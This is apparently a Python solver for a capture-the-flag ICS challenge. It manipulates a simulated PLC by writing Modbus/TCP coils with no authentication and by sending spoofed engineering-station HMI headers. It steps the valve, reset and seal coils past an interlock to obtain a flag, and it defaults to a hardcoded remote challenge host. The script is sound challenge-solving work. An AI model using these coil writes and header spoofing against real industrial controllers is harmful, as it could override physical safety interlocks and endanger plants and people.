#!/usr/bin/env python3
"""
Ash-Vault Interlock (ICS / Modbus+HMI) solver.

Drive the AVX-470 PLC into the seal-ready window via Modbus/TCP coils,
hold ASH_VAULT_SEAL_CMD for >=10 PLC scans, and read the AVX900 token
from /status.json.

Usage:
  python3 solve.py
  python3 solve.py --hmi http://HOST:HMI_PORT --modbus HOST:MB_PORT
"""

from __future__ import annotations

import argparse
import json
import socket
import struct
import sys
import time
import urllib.request


# Coil map (from ladder export AVX47_ASH_VAULT_REV4_7)
COIL_AUTO = 0
COIL_MANUAL = 1
COIL_INLET = 2
COIL_DRAIN = 3
COIL_VENT = 4
COIL_PUMP = 5
COIL_RESET = 6
COIL_SEAL = 7

# Seal window (RUNG 052) — tighter than reset permissive
SEAL_LEVEL = (38.0, 54.0)
SEAL_PRESS = (28.0, 36.0)
# Reset permissive (RUNG 030)
RESET_LEVEL = (35.0, 65.0)
RESET_PRESS = (22.0, 45.0)


class ModbusTCP:
    def __init__(self, host: str, port: int, unit: int = 1, timeout: float = 5.0):
        self.host = host
        self.port = port
        self.unit = unit
        self.timeout = timeout
        self.tid = 0

    def _transact(self, pdu: bytes) -> bytes:
        self.tid = (self.tid + 1) & 0xFFFF
        req = struct.pack(">HHHB", self.tid, 0, len(pdu) + 1, self.unit) + pdu
        with socket.create_connection((self.host, self.port), timeout=self.timeout) as s:
            s.sendall(req)
            return s.recv(4096)

    def write_coil(self, addr: int, value: bool) -> bytes:
        payload = 0xFF00 if value else 0x0000
        pdu = bytes([5]) + struct.pack(">HH", addr, payload)
        return self._transact(pdu)


def fetch_status(hmi_base: str) -> dict:
    req = urllib.request.Request(
        hmi_base.rstrip("/") + "/status.json",
        headers={
            "X-Requested-With": "AVX-HMI",
            "X-Engineering-Station": "AVX-EWS-01",
        },
    )
    with urllib.request.urlopen(req, timeout=5) as r:
        return json.loads(r.read().decode())


def fetch_ladder(hmi_base: str) -> str:
    req = urllib.request.Request(
        hmi_base.rstrip("/") + "/ladder.txt",
        headers={
            "X-Requested-With": "AVX-HMI",
            "X-Engineering-Station": "AVX-EWS-01",
        },
    )
    with urllib.request.urlopen(req, timeout=5) as r:
        return r.read().decode()


def show(st: dict, tag: str = "") -> None:
    p, o, s = st["p"], st["o"], st["s"]
    print(
        f"[{tag}] {st['m']} L={p[0]:.1f}% P={p[1]:.1f}kPa "
        f"in={o[0]} dr={o[1]} vt={o[2]} pump={o[3]} seal={o[4]} "
        f"man={s[0]} latch={s[1]} rst={s[2]} win={s[3]} tok={s[5]} bad={s[6]} "
        f"t={st.get('t')} a={st.get('a')}"
    )


def extract_flag(st: dict) -> str | None:
    for line in st.get("a", []):
        text = str(line)
        for prefix in ("HTB{", "MPTC{", "flag{", "CTF{", "picoCTF{"):
            if prefix in text:
                start = text.index(prefix)
                end = text.index("}", start) + 1
                return text[start:end]
        if "AVX900" in text and "TOKEN" in text.upper():
            # fallback: whole alarm line
            return text
    return None


def coil(mb: ModbusTCP, addr: int, value: bool, label: str = "") -> None:
    mb.write_coil(addr, value)
    print(f"  coil[{addr}]={'ON' if value else 'OFF'} {label}")


def wait_level(hmi: str, mb: ModbusTCP, target: float, timeout: float = 120.0) -> dict:
    """Drain until level <= target; manage vent so pressure stays usable."""
    t0 = time.time()
    i = 0
    while time.time() - t0 < timeout:
        st = fetch_status(hmi)
        show(st, f"drain#{i}")
        L, P = st["p"][0], st["p"][1]
        # vent closes once pressure is at/below seal mid-band
        if P <= 34.0 and st["o"][2]:
            coil(mb, COIL_VENT, False, "vent close (P in band)")
        if L <= target:
            coil(mb, COIL_DRAIN, False, "drain close")
            coil(mb, COIL_VENT, False, "vent close")
            return st
        time.sleep(1.0)
        i += 1
    raise TimeoutError("level did not reach target")


def ensure_safe_outputs(mb: ModbusTCP) -> None:
    coil(mb, COIL_MANUAL, True, "MANUAL")
    coil(mb, COIL_AUTO, False, "AUTO off")
    coil(mb, COIL_INLET, False, "inlet closed")
    coil(mb, COIL_DRAIN, False, "drain closed")
    coil(mb, COIL_VENT, False, "vent closed")
    coil(mb, COIL_PUMP, True, "pump ON")


def tune_to_seal_window(hmi: str, mb: ModbusTCP, rounds: int = 40) -> dict:
    """Nudge level/pressure into seal window with short valve pulses."""
    st = fetch_status(hmi)
    for i in range(rounds):
        ensure_safe_outputs(mb)
        time.sleep(0.8)
        st = fetch_status(hmi)
        show(st, f"tune#{i}")
        L, P = st["p"][0], st["p"][1]

        if SEAL_LEVEL[0] <= L <= SEAL_LEVEL[1] and SEAL_PRESS[0] <= P <= SEAL_PRESS[1]:
            if st["s"][0] and st["o"][3] and not any(st["o"][:3]):
                return st

        if P > SEAL_PRESS[1]:
            coil(mb, COIL_VENT, True, "vent pulse")
            time.sleep(0.8)
            coil(mb, COIL_VENT, False)
        if L > SEAL_LEVEL[1]:
            coil(mb, COIL_DRAIN, True, "drain pulse")
            time.sleep(0.6)
            coil(mb, COIL_DRAIN, False)
        if L < SEAL_LEVEL[0]:
            coil(mb, COIL_INLET, True, "inlet pulse")
            time.sleep(0.5)
            coil(mb, COIL_INLET, False)
        # pressure too low: process slowly rebuilds with pump; wait
        time.sleep(0.7)
        st = fetch_status(hmi)
    return st


def solve(hmi: str, mb_host: str, mb_port: int) -> str:
    mb = ModbusTCP(mb_host, mb_port)

    print("[*] Initial state")
    st = fetch_status(hmi)
    show(st, "init")

    try:
        ladder = fetch_ladder(hmi)
        print(f"[*] ladder.txt OK ({len(ladder)} bytes)")
    except Exception as exc:
        print(f"[!] ladder fetch failed (continuing with known map): {exc}")

    print("[*] Switch to MANUAL, close inlet, keep recirculation pump")
    coil(mb, COIL_MANUAL, True)
    coil(mb, COIL_AUTO, False)
    coil(mb, COIL_INLET, False)
    coil(mb, COIL_PUMP, True)
    coil(mb, COIL_SEAL, False)
    time.sleep(1.0)

    print("[*] Open drain + vent to leave unsafe full/high-pressure state")
    coil(mb, COIL_DRAIN, True)
    coil(mb, COIL_VENT, True)
    wait_level(hmi, mb, target=46.0)
    time.sleep(1.2)

    print("[*] Fine-tune into seal window (L 38-54, P 28-36)")
    st = tune_to_seal_window(hmi, mb)
    ensure_safe_outputs(mb)
    time.sleep(1.5)
    st = fetch_status(hmi)
    show(st, "pre-reset")

    if not st["s"][2]:
        # still try if inside reset permissive band
        L, P = st["p"][0], st["p"][1]
        print(f"[!] reset_permissive=0 (L={L}, P={P}) — waiting settle")
        time.sleep(2.0)
        st = fetch_status(hmi)
        show(st, "pre-reset2")

    print("[*] Pulse pressure-latch reset (coil 6)")
    coil(mb, COIL_RESET, True)
    time.sleep(0.35)
    coil(mb, COIL_RESET, False)
    time.sleep(1.0)
    st = fetch_status(hmi)
    show(st, "post-reset")
    if st["s"][1] or st["s"][6]:
        raise RuntimeError("latch still active or bad-sequence after reset")

    print("[*] Assert seal command and hold >=10 PLC scans")
    ensure_safe_outputs(mb)
    coil(mb, COIL_SEAL, True)

    for i in range(45):
        time.sleep(1.0)
        st = fetch_status(hmi)
        show(st, f"seal#{i}")
        flag = extract_flag(st)
        if flag and flag.startswith(("HTB{", "MPTC{", "flag{", "CTF{", "picoCTF{")):
            return flag
        if st["s"][5]:
            flag = extract_flag(st)
            if flag:
                return flag
        if st["s"][6]:
            raise RuntimeError("bad_sequence_latch set during seal")

    raise RuntimeError("seal held but AVX900 token never appeared")


def parse_args() -> argparse.Namespace:
    ap = argparse.ArgumentParser(description="Ash-Vault Interlock ICS solver")
    ap.add_argument("--hmi", default="http://154.57.164.75:30913", help="HMI base URL")
    ap.add_argument(
        "--modbus",
        default="154.57.164.75:30354",
        help="Modbus host:port",
    )
    return ap.parse_args()


def main() -> int:
    args = parse_args()
    host, _, port_s = args.modbus.partition(":")
    port = int(port_s or "502")
    try:
        flag = solve(args.hmi, host, port)
    except Exception as exc:
        print(f"[-] FAIL: {exc}", file=sys.stderr)
        return 1
    print(f"[+] FLAG: {flag}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
